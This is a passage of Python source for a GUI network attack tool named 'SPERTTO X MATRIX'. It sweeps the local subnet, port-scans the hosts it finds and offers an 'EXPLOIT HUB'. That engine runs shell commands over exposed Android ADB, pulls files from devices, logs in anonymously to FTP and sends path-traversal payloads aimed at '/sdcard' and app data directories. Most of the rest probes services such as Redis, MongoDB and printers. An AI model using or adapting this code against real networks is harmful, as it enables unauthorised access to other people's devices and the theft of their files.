                    capture_output=True, text=True, timeout=timeout + 2
                )
                return "TTL=" in result.stdout or "ttl=" in result.stdout
            else:
                result = subprocess.run(
                    ["ping", "-c", "1", "-W", str(timeout), ip],
                    capture_output=True, text=True, timeout=timeout + 2
                )
                return result.returncode == 0
        except Exception:
            return False
    
    @classmethod
    def sweep_subnet(cls, subnet: str, max_workers: int = 100, timeout: int = 1) -> List[str]:
        try:
            net = ipaddress.ip_network(subnet, strict=False)
            hosts = [str(h) for h in net.hosts()]
        except Exception:
            return []
        alive = []
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = {executor.submit(cls.ping_host, ip, timeout): ip for ip in hosts}
            for future in as_completed(futures):
                ip = futures[future]
                try:
                    if future.result():
                        alive.append(ip)
                except Exception:
                    pass
        return alive

class PortScanner:
    @staticmethod
    def quick_probe(ip: str, port: int, timeout: float = 0.5) -> bool:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            r = s.connect_ex((ip, port))
            s.close()
            return r == 0
        except Exception:
            return False
    
    @classmethod
    def scan_host(cls, target: str, ports: List[int], max_workers: int = 100,
                  timeout: float = 0.5, progress_callback: Optional[Callable] = None) -> List[int]:
        open_ports = []
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = {executor.submit(cls.quick_probe, target, port, timeout): port for port in ports}
            for i, future in enumerate(as_completed(futures)):
                port = futures[future]
                try:
                    if future.result():
                        open_ports.append(port)
                except Exception:
                    pass
                if progress_callback:
                    progress_callback(i + 1, len(ports), port)
        return sorted(open_ports)
    
    @classmethod
    def full_scan(cls, target: str, start: int = 1, end: int = 10000,
                  max_workers: int = 200, progress_callback: Optional[Callable] = None) -> List[int]:
        return cls.scan_host(target, list(range(start, end + 1)), max_workers, 0.3, progress_callback)

# ================================================================================
# EXPLOIT ENGINE
# ================================================================================
class ExploitEngine:
    def __init__(self, log_callback: Callable = print):
        self.log = log_callback
        self._lock = threading.Lock()
    
    def run_adb_shell(self, target: str, command: str = "id") -> str:
        try:
            r1 = subprocess.run(["adb", "connect", f"{target}:5555"], capture_output=True, text=True, timeout=10)
            if "connected" not in r1.stdout.lower() and "already" not in r1.stdout.lower():
                return "[FAIL] ADB connect failed"
            r2 = subprocess.run(["adb", "-s", f"{target}:5555", "shell", command],
                              capture_output=True, text=True, timeout=15)
            return f"[OK] {r2.stdout.strip()}" if r2.returncode == 0 else f"[ERR] {r2.stderr.strip()}"
        except FileNotFoundError:
            return "[ERR] adb not found"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_adb_pull(self, target: str, remote: str, local: str = "/tmp/spertto_pull") -> str:
        try:
            subprocess.run(["adb", "connect", f"{target}:5555"], capture_output=True, timeout=10)
            r = subprocess.run(["adb", "-s", f"{target}:5555", "pull", remote, local],
                               capture_output=True, text=True, timeout=30)
            return f"[OK] Pulled to {local}" if r.returncode == 0 else f"[ERR] {r.stderr}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_ftp_exploit(self, target: str, port: int = 21) -> str:
        try:
            from ftplib import FTP
            ftp = FTP(timeout=8)
            ftp.connect(target, port)
            ftp.login("anonymous", "anonymous")
            lines = []
            ftp.retrlines("LIST", lines.append)
            ftp.quit()
            return "[OK] FTP Anonymous Login SUCCESS!\n" + "\n".join(lines[:20])
        except Exception as e:
            return f"[ERR] FTP: {e}"
    
    def run_http_probe(self, target: str, port: int = 80, path: str = "/") -> str:
        try:
            url = f"http://{target}:{port}{path}"
            r = requests.get(url, timeout=8, headers={"User-Agent": "SPERTTO-X/6.0"})
            return f"[OK] HTTP {r.status_code}\n{r.text[:500]}"
        except Exception as e:
            return f"[ERR] HTTP: {e}"
    
    def run_http_traversal(self, target: str, port: int = 2999) -> str:
        payloads = ["../../sdcard/", "../../data/data/", "..%2f..%2f"]
        results = []
        for payload in payloads:
            try:
                url = f"http://{target}:{port}/{payload}"
                r = requests.get(url, timeout=5, headers={"User-Agent": "SPERTTO-X/6.0"})
                if r.status_code == 200 and len(r.text) > 50:
                    results.append(f"[HIT] {url} -> {len(r.text)} bytes")
            except Exception:
                pass
        return "\n".join(results) if results else "[INFO] No traversal detected"
    
    def run_telnet_probe(self, target: str, port: int = 23) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            banner = s.recv(1024).decode("utf-8", errors="ignore").strip()
            s.close()
            return f"[OK] Telnet: {banner}" if banner else "[OK] Telnet open"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_ssh_probe(self, target: str, port: int = 22) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            banner = s.recv(1024).decode("utf-8", errors="ignore").strip()
            s.close()
            return f"[OK] SSH: {banner}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_vnc_probe(self, target: str, port: int = 5900) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            banner = s.recv(1024).decode("utf-8", errors="ignore").strip()
            s.close()
            return f"[OK] VNC: {banner}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_smb_probe(self, target: str, port: int = 445) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            s.close()
            return "[OK] SMB open -- try: smbclient -L //<target>"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_upnp_probe(self, target: str, port: int = 1900) -> str:
        try:
            msg = ("M-SEARCH * HTTP/1.1\r\n"
                   "HOST: 239.255.255.250:1900\r\n"
                   'MAN: "ssdp:discover"\r\n'
                   "MX: 2\r\n"
                   "ST: ssdp:all\r\n\r\n")
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(5)
            s.sendto(msg.encode(), (target, port))
            data, addr = s.recvfrom(4096)
            s.close()
            return f"[OK] SSDP: {data.decode('utf-8', errors='ignore')[:500]}"
        except socket.timeout:
            return "[INFO] SSDP timeout"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_redis_probe(self, target: str, port: int = 6379) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            s.send(b"INFO\r\n")
            resp = s.recv(4096).decode("utf-8", errors="ignore")
            s.close()
            return f"[OK] Redis: {resp[:500]}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_mongodb_probe(self, target: str, port: int = 27017) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            query = b"\x3d\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00" + b"\x00"*28
            query += b"admin.\x00isMaster\x00\x00\x00\x00\x00\xff\xff\xff\xff"
            s.send(query)
            resp = s.recv(4096).decode("utf-8", errors="ignore")
            s.close()
            return f"[OK] MongoDB: {resp[:500]}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_elasticsearch_probe(self, target: str, port: int = 9200) -> str:
        try:
            url = f"http://{target}:{port}/_cluster/health"
            r = requests.get(url, timeout=8, headers={"User-Agent": "SPERTTO-X/6.0"})
            return f"[OK] ES: {r.text[:500]}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_rtsp_probe(self, target: str, port: int = 554) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            req = f"DESCRIBE rtsp://{target}:{port}/live RTSP/1.0\r\nCSeq: 1\r\n\r\n"
            s.send(req.encode())
            resp = s.recv(1024).decode("utf-8", errors="ignore")
            s.close()
            return f"[OK] RTSP: {resp[:500]}"
        except Exception as e:
            return f"[ERR] {e}"
    
    def run_printer_probe(self, target: str, port: int = 9100) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            s.send(b"\x1b%-12345X@PJL INFO ID\r\n\x1b%-12345X\r\n")
            resp = s.recv(1024).decode("utf-8", errors="ignore")
            s.close()
            return f"[OK] Printer: {resp[:500]}"
        except Exception as e:
            return f"[ERR] {e}"

# ================================================================================
# MAIN APPLICATION CLASS
# ================================================================================
class SperttoApp:
    def __init__(self, page: ft.Page):
        self.page = page
        self.page.title = "SPERTTO X MATRIX v6.0"
        self.page.theme_mode = ft.ThemeMode.DARK
        self.page.bgcolor = C.BG
        self.page.padding = 0
        self.page.spacing = 0
        
        self.config = ResponsiveConfig(page)
        self.devices: List[DeviceInfo] = []
        self.selected_device: Optional[DeviceInfo] = None
        self.scanning = False
        self.logs: List[str] = []
        self.cast_devices: List[dict] = []
        
        # Refs for dynamic updates
        self.device_list_ref = ft.Ref[ft.Column]()
        self.log_view_ref = ft.Ref[ft.ListView]()
        self.progress_ref = ft.Ref[ft.ProgressBar]()
        self.status_text_ref = ft.Ref[ft.Text]()
        self.scan_btn_ref = ft.Ref[ft.ElevatedButton]()
        self.tabs_ref = ft.Ref[ft.Tabs]()
        
        self.exploit_engine = ExploitEngine(self._add_log)
        
        self._build_ui()
        self._setup_page_events()
    
    def _add_log(self, msg: str):
        timestamp = datetime.now().strftime("%H:%M:%S")
        line = f"[{timestamp}] {msg}"
        self.logs.append(line)
        if len(self.logs) > 500:
            self.logs.pop(0)
        if self.log_view_ref.current:
            self.log_view_ref.current.controls.append(
                ft.Text(line, size=11, color=C.CYAN, font_family="Consolas")
            )
            if len(self.log_view_ref.current.controls) > 100:
                self.log_view_ref.current.controls.pop(0)
            self.log_view_ref.current.update()
    
    def _show_toast(self, message: str, color: str = C.CYAN):
        self.page.snack_bar = ft.SnackBar(
            content=ft.Text(message, color=C.WHITE, weight=ft.FontWeight.BOLD),
            bgcolor=color,
            duration=3000
        )
        self.page.snack_bar.open = True
        self.page.update()
    
    def _build_ui(self):
        # Header
        self.header = self._build_header()
        
        # Sidebar (desktop) / Bottom Nav (mobile)
        self.sidebar = self._build_sidebar()
        self.bottom_nav = self._build_bottom_nav()
        
        # Main Content Area
        self.content_area = ft.Container(
            content=self._build_discovery_tab(),
            expand=True,
            padding=ft.Padding(left=self.config.card_padding, right=self.config.card_padding, top=self.config.card_padding, bottom=self.config.card_padding),
            bgcolor=C.BG
        )
        
        # Log Panel
        self.log_panel = self._build_log_panel()
        
        # Main Layout
        if self.config.is_mobile:
            self.main_layout = ft.Column([
                self.header,
                self.content_area,
                self.log_panel,
                self.bottom_nav
            ], expand=True, spacing=0)
        else:
            self.main_layout = ft.Row([
                self.sidebar,
                ft.Column([
                    self.header,
                    ft.Row([
                        self.content_area,
                        self.log_panel
                    ], expand=True)
                ], expand=True)
            ], expand=True)
        
        self.page.add(ft.SafeArea(self.main_layout))
    
    def _build_header(self) -> ft.Container:
        return ft.Container(
            height=self.config.header_height,
            bgcolor=C.BG_ELEVATED,
            border=ft.Border.only(bottom=ft.BorderSide(1, C.BORDER)),
            padding=ft.Padding(left=20, right=20, top=0, bottom=0),
            content=ft.Row([
                ft.Icon(ft.Icons.SECURITY, color=C.CYAN, size=28),
                ft.Text("SPERTTO", size=24, weight=ft.FontWeight.BOLD, color=C.CYAN),
                ft.Text("X MATRIX", size=24, weight=ft.FontWeight.W_300, color=C.PINK),
                ft.Container(expand=True),
                ft.Container(
                    content=ft.Row([
                        ft.Icon(ft.Icons.CIRCLE, color=C.MINT, size=8),
                        ft.Text("ONLINE", size=12, color=C.MINT)
                    ]),
                    bgcolor=C.MINT_GLOW,
                    border_radius=20,
                    padding=ft.Padding(left=12, right=12, top=6, bottom=6)
                )
            ], alignment=ft.MainAxisAlignment.START)
        )
    
    def _build_sidebar(self) -> ft.Container:
        if self.config.is_mobile:
            return ft.Container(width=0)
        
        nav_items = [
            (ft.Icons.EXPLORE, "Discovery", 0),
            (ft.Icons.BUG_REPORT, "Exploit", 1),
            (ft.Icons.TV, "TV Control", 2),
            (ft.Icons.ASSESSMENT, "Auditor", 3),
            (ft.Icons.INSERT_DRIVE_FILE, "Reports", 4),
            (ft.Icons.SETTINGS, "System", 5)
        ]
        
        def nav_click(e, idx):
            self._switch_tab(idx)
        
        return ft.Container(
            width=self.config.sidebar_width,
            bgcolor=C.BG_ELEVATED,
            border=ft.Border.only(right=ft.BorderSide(1, C.BORDER)),
            padding=ft.Padding(left=12, right=12, top=12, bottom=12),
            content=ft.Column([
                ft.Text("NAVIGATION", size=10, color=C.DIM, weight=ft.FontWeight.BOLD),
                ft.Divider(height=1, color=C.BORDER),
                *[
                    ft.Container(
                        content=ft.Row([
                            ft.Icon(icon, color=C.CYAN if i == 0 else C.GRAY, size=20),
                            ft.Text(label, size=14, color=C.WHITE if i == 0 else C.GRAY)
                        ]),
                        padding=ft.Padding(left=12, right=12, top=12, bottom=12),
                        border_radius=8,
                        bgcolor=C.PANEL_HOVER if i == 0 else None,
                        on_click=lambda e, idx=i: nav_click(e, idx),
                        data=i
                    ) for i, (icon, label, _) in enumerate(nav_items)
                ]
            ])
        )
    
    def _build_bottom_nav(self) -> ft.NavigationBar:
        if not self.config.is_mobile:
            return ft.NavigationBar(height=0)
        
        return ft.NavigationBar(
            bgcolor=C.BG_ELEVATED,
            selected_index=0,
            on_change=lambda e: self._switch_tab(e.control.selected_index),
            destinations=[
                ft.NavigationDestination(icon=ft.Icons.EXPLORE, label="Scan"),
                ft.NavigationDestination(icon=ft.Icons.BUG_REPORT, label="Exploit"),
                ft.NavigationDestination(icon=ft.Icons.TV, label="TV"),
                ft.NavigationDestination(icon=ft.Icons.ASSESSMENT, label="Audit"),
                ft.NavigationDestination(icon=ft.Icons.SETTINGS, label="System")
            ]
        )
    
    def _build_discovery_tab(self) -> ft.Column:
        scan_btn = ft.Button(
            "START DISCOVERY",
            icon=ft.Icons.PLAY_ARROW,
            bgcolor=C.CYAN,
            color=C.BG,
            on_click=self._start_discovery,
            ref=self.scan_btn_ref
        )
        
        progress = ft.ProgressBar(
            value=0,
            bgcolor=C.BORDER,
            color=C.CYAN,
            height=4,
            ref=self.progress_ref
        )
        
        status = ft.Text("Ready to scan", size=12, color=C.GRAY, ref=self.status_text_ref)
        
        device_list = ft.Column(
            scroll=ft.ScrollMode.AUTO,
            expand=True,
            ref=self.device_list_ref,
            spacing=8
        )
        
        return ft.Column([
            ft.Row([
                scan_btn,
                ft.Container(expand=True),
                ft.IconButton(ft.Icons.REFRESH, icon_color=C.CYAN, on_click=self._rescan),
                ft.IconButton(ft.Icons.CLEAR_ALL, icon_color=C.RED, on_click=self._clear_devices)
            ]),
            progress,
            status,
            ft.Divider(height=1, color=C.BORDER),
            ft.Container(
                content=device_list,
                expand=True,
                border=ft.Border.all(1, C.BORDER),
                border_radius=8,
                padding=ft.Padding(left=8, right=8, top=8, bottom=8),
                bgcolor=C.PANEL
            )
        ], expand=True, spacing=12)
    
    def _build_exploit_tab(self) -> ft.Column:
        self.exploit_target = ft.TextField(
            label="Target IP",
            hint_text="192.168.1.1",
            border_color=C.CYAN,
            text_style=ft.TextStyle(color=C.WHITE),
            label_style=ft.TextStyle(color=C.CYAN)
        )
        
        self.exploit_port = ft.Dropdown(
            label="Port/Service",
            options=[ft.dropdown.Option(str(p), f"{p} - {VULN_DB[p].service}") 
                    for p in sorted(VULN_DB.keys())],
            border_color=C.CYAN,
            text_style=ft.TextStyle(color=C.WHITE),
            label_style=ft.TextStyle(color=C.CYAN)
        )
        
        self.exploit_result = ft.ListView(expand=True, spacing=4)
        
        def run_exploit(e):
            target = self.exploit_target.value
            port = int(self.exploit_port.value) if self.exploit_port.value else 0
            if not target or not port:
                self._show_toast("Enter target and port!", C.RED)
                return
            
            self._add_log(f"Exploiting {target}:{port}...")
            self.page.update()
            
            def exploit_worker():
                engine = self.exploit_engine
                result = "[INFO] No exploit available"
                
                if port == 5555:
                    result = engine.run_adb_shell(target, "id")
                elif port == 21:
                    result = engine.run_ftp_exploit(target)
                elif port == 80:
                    result = engine.run_http_probe(target, 80)
                elif port == 2999:
                    result = engine.run_http_traversal(target)
                elif port == 23:
                    result = engine.run_telnet_probe(target)
                elif port == 22:
                    result = engine.run_ssh_probe(target)
                elif port == 5900:
                    result = engine.run_vnc_probe(target)
                elif port == 445:
                    result = engine.run_smb_probe(target)
                elif port == 1900:
                    result = engine.run_upnp_probe(target)
                elif port == 6379:
                    result = engine.run_redis_probe(target)
                elif port == 27017:
                    result = engine.run_mongodb_probe(target)
                elif port == 9200:
                    result = engine.run_elasticsearch_probe(target)
                elif port == 554:
                    result = engine.run_rtsp_probe(target)
                elif port == 9100:
                    result = engine.run_printer_probe(target)
                
                self._add_log(result)
                self.page.update()
            
            threading.Thread(target=exploit_worker, daemon=True).start()
        
        return ft.Column([
            ft.Text("EXPLOIT HUB", size=20, weight=ft.FontWeight.BOLD, color=C.PINK),
            ft.Row([
                self.exploit_target,
                self.exploit_port
            ]),
            ft.Button(
                "EXECUTE",
                icon=ft.Icons.FLASH_ON,
                bgcolor=C.PINK,
                color=C.WHITE,
                on_click=run_exploit
            ),
            ft.Divider(height=1, color=C.BORDER),
            ft.Container(
                content=self.exploit_result,
                expand=True,
                bgcolor=C.PANEL,
                border_radius=8,
                padding=ft.Padding(left=12, right=12, top=12, bottom=12)
            )
        ], expand=True, spacing=12)
    
    def _build_tv_tab(self) -> ft.Column:
        self.cast_list = ft.Column(scroll=ft.ScrollMode.AUTO, expand=True)
        
        def discover_cast(e):
            self._add_log("Scanning for Chromecast/AirPlay devices...")
            # mDNS simulation - would use zeroconf in production
            self.cast_list.controls.clear()
            for dev in self.devices:
                if dev.is_cast or any(p in [8008, 8009, 7000] for p, _ in dev.open_ports):
                    self.cast_list.controls.append(
                        self._build_cast_card(dev)
                    )
            self.page.update()
        
        def kill_cast(e):
            self._add_log("Kill Cast session requested")
            self._show_toast("Cast session terminated", C.ORANGE)
        
        return ft.Column([
            ft.Text("TV CONTROL", size=20, weight=ft.FontWeight.BOLD, color=C.PURPLE),
            ft.Row([
                ft.Button("DISCOVER", icon=ft.Icons.SEARCH, on_click=discover_cast, bgcolor=C.PURPLE, color=C.WHITE),
                ft.Button("KILL CAST", icon=ft.Icons.STOP, on_click=kill_cast, bgcolor=C.RED, color=C.WHITE)
            ]),
            self.cast_list
        ], expand=True, spacing=12)
    
    def _build_cast_card(self, device: DeviceInfo) -> ft.Card:
        return ft.Card(
            content=ft.Container(
                padding=ft.Padding(left=16, right=16, top=16, bottom=16),
                content=ft.Column([
                    ft.Row([
                        ft.Icon(ft.Icons.TV, color=C.PURPLE),
                        ft.Text(device.name, size=16, weight=ft.FontWeight.BOLD, color=C.WHITE),
                        ft.Container(expand=True),
                        ft.Text(device.ip, size=12, color=C.DIM)
                    ]),
                    ft.Text(f"Ports: {', '.join(str(p) for p, _ in device.open_ports)}", size=12, color=C.GRAY),
                    ft.Row([
                        ft.Button("Play", icon=ft.Icons.PLAY_ARROW, bgcolor=C.MINT, color=C.BG),
                        ft.Button("Pause", icon=ft.Icons.PAUSE, bgcolor=C.YELLOW, color=C.BG),
                        ft.Button("Stop", icon=ft.Icons.STOP, bgcolor=C.RED, color=C.WHITE)
                    ])
                ])
            ),
            color=C.PANEL
        )
    
    def _build_auditor_tab(self) -> ft.Column:
        self.audit_results = ft.Column(scroll=ft.ScrollMode.AUTO, expand=True)
        
        def run_audit(e):
            self.audit_results.controls.clear()
            for dev in self.devices:
                risk = dev.risk_score
                color = C.RED if risk > 75 else C.ORANGE if risk > 50 else C.YELLOW if risk > 25 else C.MINT
                
                self.audit_results.controls.append(
                    ft.Card(
                        content=ft.Container(
                            padding=ft.Padding(left=16, right=16, top=16, bottom=16),
                            content=ft.Column([
                                ft.Row([
                                    ft.Icon(ft.Icons.DEVICE_UNKNOWN if not dev.fingerprint else dev.fingerprint[0][2], color=color),
                                    ft.Text(dev.name or dev.ip, size=16, weight=ft.FontWeight.BOLD),
                                    ft.Container(expand=True),
                                    ft.Container(
                                        content=ft.Text(f"{risk}%", color=C.BG, weight=ft.FontWeight.BOLD),
                                        bgcolor=color,
                                        border_radius=20,
                                        padding=ft.Padding(left=12, right=12, top=4, bottom=4)
                                    )
                                ]),
                                ft.Text(f"Type: {dev.device_type}", size=12, color=C.GRAY),
                                ft.Text(f"Open Ports: {len(dev.open_ports)}", size=12, color=C.GRAY),
                                *[
                                    ft.Row([
                                        ft.Icon(ft.Icons.WARNING, color=VULN_DB[p].risk.color, size=16),
                                        ft.Text(f"Port {p}: {VULN_DB[p].service} - {VULN_DB[p].risk.label}", 
                                             size=12, color=VULN_DB[p].risk.color)
                                    ]) for p, _ in dev.open_ports if p in VULN_DB
                                ]
                            ])
                        ),
                        color=C.PANEL
                    )
                )
            self.page.update()
        
        return ft.Column([
            ft.Text("SECURITY AUDITOR", size=20, weight=ft.FontWeight.BOLD, color=C.ORANGE),
            ft.Button("RUN AUDIT", icon=ft.Icons.ASSESSMENT, on_click=run_audit, bgcolor=C.ORANGE, color=C.BG),
            self.audit_results
        ], expand=True, spacing=12)
    
    def _build_reports_tab(self) -> ft.Column:
        return ft.Column([
            ft.Text("REPORTS", size=20, weight=ft.FontWeight.BOLD, color=C.YELLOW),
            ft.Text("Export scan results and audit findings", color=C.GRAY),
            ft.Button("EXPORT JSON", icon=ft.Icons.DOWNLOAD, bgcolor=C.YELLOW, color=C.BG),
            ft.Button("EXPORT PDF", icon=ft.Icons.PICTURE_AS_PDF, bgcolor=C.RED, color=C.WHITE)
        ], expand=True, spacing=12)
    
    def _build_system_tab(self) -> ft.Column:
        return ft.Column([
            ft.Text("SYSTEM", size=20, weight=ft.FontWeight.BOLD, color=C.GRAY),
            ft.Text(f"Platform: {OS_PLATFORM.upper()}", color=C.GRAY),
            ft.Text(f"Hostname: {HOSTNAME}", color=C.GRAY),
            ft.Text(f"Mobile Mode: {IS_MOBILE}", color=C.GRAY),
            ft.Divider(height=1, color=C.BORDER),
            ft.Text("SETTINGS", size=16, weight=ft.FontWeight.BOLD, color=C.CYAN),
            ft.Row([ft.Text("Dark Mode", color=C.WHITE), ft.Switch(value=True)]),
            ft.Row([ft.Text("Auto-Scan", color=C.WHITE), ft.Switch(value=False)]),
            ft.Row([ft.Text("Max Threads", color=C.WHITE), ft.Slider(min=10, max=500, value=100, divisions=49)])
        ], expand=True, spacing=12)
    
    def _build_log_panel(self) -> ft.Container:
        log_view = ft.ListView(
            expand=True,
            spacing=2,
            auto_scroll=True,
            ref=self.log_view_ref
        )
        
        return ft.Container(
            width=0 if self.config.is_mobile else 350,
            height=150 if self.config.is_mobile else None,
            bgcolor=C.BG_ELEVATED,
            border=ft.Border.only(
                left=ft.BorderSide(1, C.BORDER) if not self.config.is_mobile else None,
                top=ft.BorderSide(1, C.BORDER) if self.config.is_mobile else None
            ),
            padding=ft.Padding(left=8, right=8, top=8, bottom=8),
            content=ft.Column([
                ft.Row([
                    ft.Text("TERMINAL", size=10, color=C.DIM, weight=ft.FontWeight.BOLD),
                    ft.Container(expand=True),
                    ft.IconButton(ft.Icons.CLEAR_ALL, icon_color=C.DIM, icon_size=16, on_click=self._clear_logs)
                ]),
                ft.Container(content=log_view, expand=True, border_radius=4, bgcolor=C.BG)
            ])
        )
    
    def _switch_tab(self, index: int):
        tabs = [
            self._build_discovery_tab(),
            self._build_exploit_tab(),
            self._build_tv_tab(),
            self._build_auditor_tab(),
            self._build_reports_tab() if not self.config.is_mobile else self._build_system_tab(),
            self._build_system_tab() if not self.config.is_mobile else self._build_system_tab()
        ]
        
        if index < len(tabs):
            self.content_area.content = tabs[index]
            self.content_area.update()
    
    def _start_discovery(self, e):
        if self.scanning:
            return
        
        self.scanning = True
        self.devices.clear()
        if self.device_list_ref.current:
            self.device_list_ref.current.controls.clear()
        
        self.scan_btn_ref.current.text = "SCANNING..."
        self.scan_btn_ref.current.bgcolor = C.ORANGE
        self.page.update()
        
        def scan_worker():
            try:
                # ARP scan
                self._add_log("Phase 1: ARP table enumeration...")
                arp_results = ARPScanner.scan()
                self._add_log(f"Found {len(arp_results)} ARP entries")
                
                # Ping sweep
                self._add_log("Phase 2: ICMP ping sweep...")
                try:
                    subnet = ".".join(socket.gethostbyname(socket.gethostname()).split(".")[:3]) + ".0/24"
                except:
                    subnet = "192.168.1.0/24"
                
                alive_hosts = PingSweeper.sweep_subnet(subnet, max_workers=50)
                self._add_log(f"Alive hosts: {len(alive_hosts)}")
                
                all_ips = list(set([ip for ip, _ in arp_results] + alive_hosts))
                
                # Port scan each host
                total = len(all_ips)
                for i, ip in enumerate(all_ips):
                    if not self.scanning:
                        break
                    
                    self.page.controls[0].content.controls[0].content.controls[1].value = f"Scanning {ip} ({i+1}/{total})"
                    self.page.update()
                    
                    open_ports = PortScanner.scan_host(ip, PRIORITY_PORTS, max_workers=100, timeout=0.5)
                    
                    if open_ports:
                        dev = DeviceInfo(ip=ip)
                        dev.open_ports = [(p, VULN_DB.get(p, VulnProfile(p, "Unknown", "TCP", RiskLevel.INFO, "Unknown service"))) for p in open_ports]
                        dev.services = [VULN_DB[p].service for p in open_ports if p in VULN_DB]
                        
                        # Fingerprint
                        fingerprints = DeviceFingerprinter.fingerprint(set(open_ports))
                        if fingerprints:
                            dev.device_type = fingerprints[0][0]
                            dev.confidence = fingerprints[0][1]
                        
                        # Check if cast device
                        dev.is_cast = any(p in [8008, 8009, 7000] for p in open_ports)
                        
                        self.devices.append(dev)
                        self._add_device_card(dev)
                
                self._add_log(f"Discovery complete. {len(self.devices)} devices found.")
                self._show_toast(f"Found {len(self.devices)} devices", C.MINT)
                
            except Exception as e:
                self._add_log(f"[ERROR] {str(e)}")
                self._show_toast(f"Error: {str(e)}", C.RED)
            
            finally:
                self.scanning = False
                self.scan_btn_ref.current.text = "START DISCOVERY"
                self.scan_btn_ref.current.bgcolor = C.CYAN
                self.page.update()
        
        threading.Thread(target=scan_worker, daemon=True).start()
    
    def _add_device_card(self, device: DeviceInfo):
        risk_color = C.MINT if device.risk_score < 25 else C.YELLOW if device.risk_score < 50 else C.ORANGE if device.risk_score < 75 else C.RED
        
        card = ft.Card(
            content=ft.Container(
                padding=ft.Padding(left=self.config.card_padding, right=self.config.card_padding, top=self.config.card_padding, bottom=self.config.card_padding),
                on_click=lambda e, d=device: self._select_device(d),
                content=ft.Column([
                    ft.Row([
                        ft.Icon(ft.Icons.DEVICE_UNKNOWN if not device.fingerprint else device.fingerprint[0][2], 
                             color=risk_color, size=24),
                        ft.Column([
                            ft.Text(device.name or device.ip, size=14, weight=ft.FontWeight.BOLD, color=C.WHITE),
                            ft.Text(f"{device.device_type} ({device.confidence}%)", size=11, color=C.GRAY)
                        ], spacing=2),
                        ft.Container(expand=True),
                        ft.Container(
                            content=ft.Text(str(device.risk_score), color=C.BG, weight=ft.FontWeight.BOLD, size=12),
                            bgcolor=risk_color,
                            border_radius=12,
                            padding=ft.Padding(left=8, right=8, top=4, bottom=4)
                        )
                    ]),
                    ft.Text(f"Ports: {', '.join(str(p) for p, _ in device.open_ports)}", size=11, color=C.DIM)
                ])
            ),
            color=C.PANEL,
            elevation=2
        )
        
        if self.device_list_ref.current:
            self.device_list_ref.current.controls.append(card)
            self.device_list_ref.current.update()
    
    def _select_device(self, device: DeviceInfo):
        self.selected_device = device
        self._add_log(f"Selected: {device.ip} ({device.device_type})")
        self.exploit_target.value = device.ip
        if self.exploit_port.value:
            self.exploit_port.value = str(device.open_ports[0][0]) if device.open_ports else ""
        self.page.update()
    
    def _rescan(self, e):
        self._clear_devices(e)
        self._start_discovery(e)
    
    def _clear_devices(self, e=None):
        self.devices.clear()
        if self.device_list_ref.current:
            self.device_list_ref.current.controls.clear()
            self.device_list_ref.current.update()
        self._add_log("Device list cleared")
    
    def _clear_logs(self, e=None):
        self.logs.clear()
        if self.log_view_ref.current:
            self.log_view_ref.current.controls.clear()
            self.log_view_ref.current.update()
    
    def _setup_page_events(self):
        def on_resize(e):
            self.config = ResponsiveConfig(self.page)
            self.page.clean()
            self._build_ui()
        
        self.page.on_resize = on_resize


# ================================================================================
# ENTRY POINT
# ================================================================================
def main(page: ft.Page):
    app = SperttoApp(page)

ft.run(main)
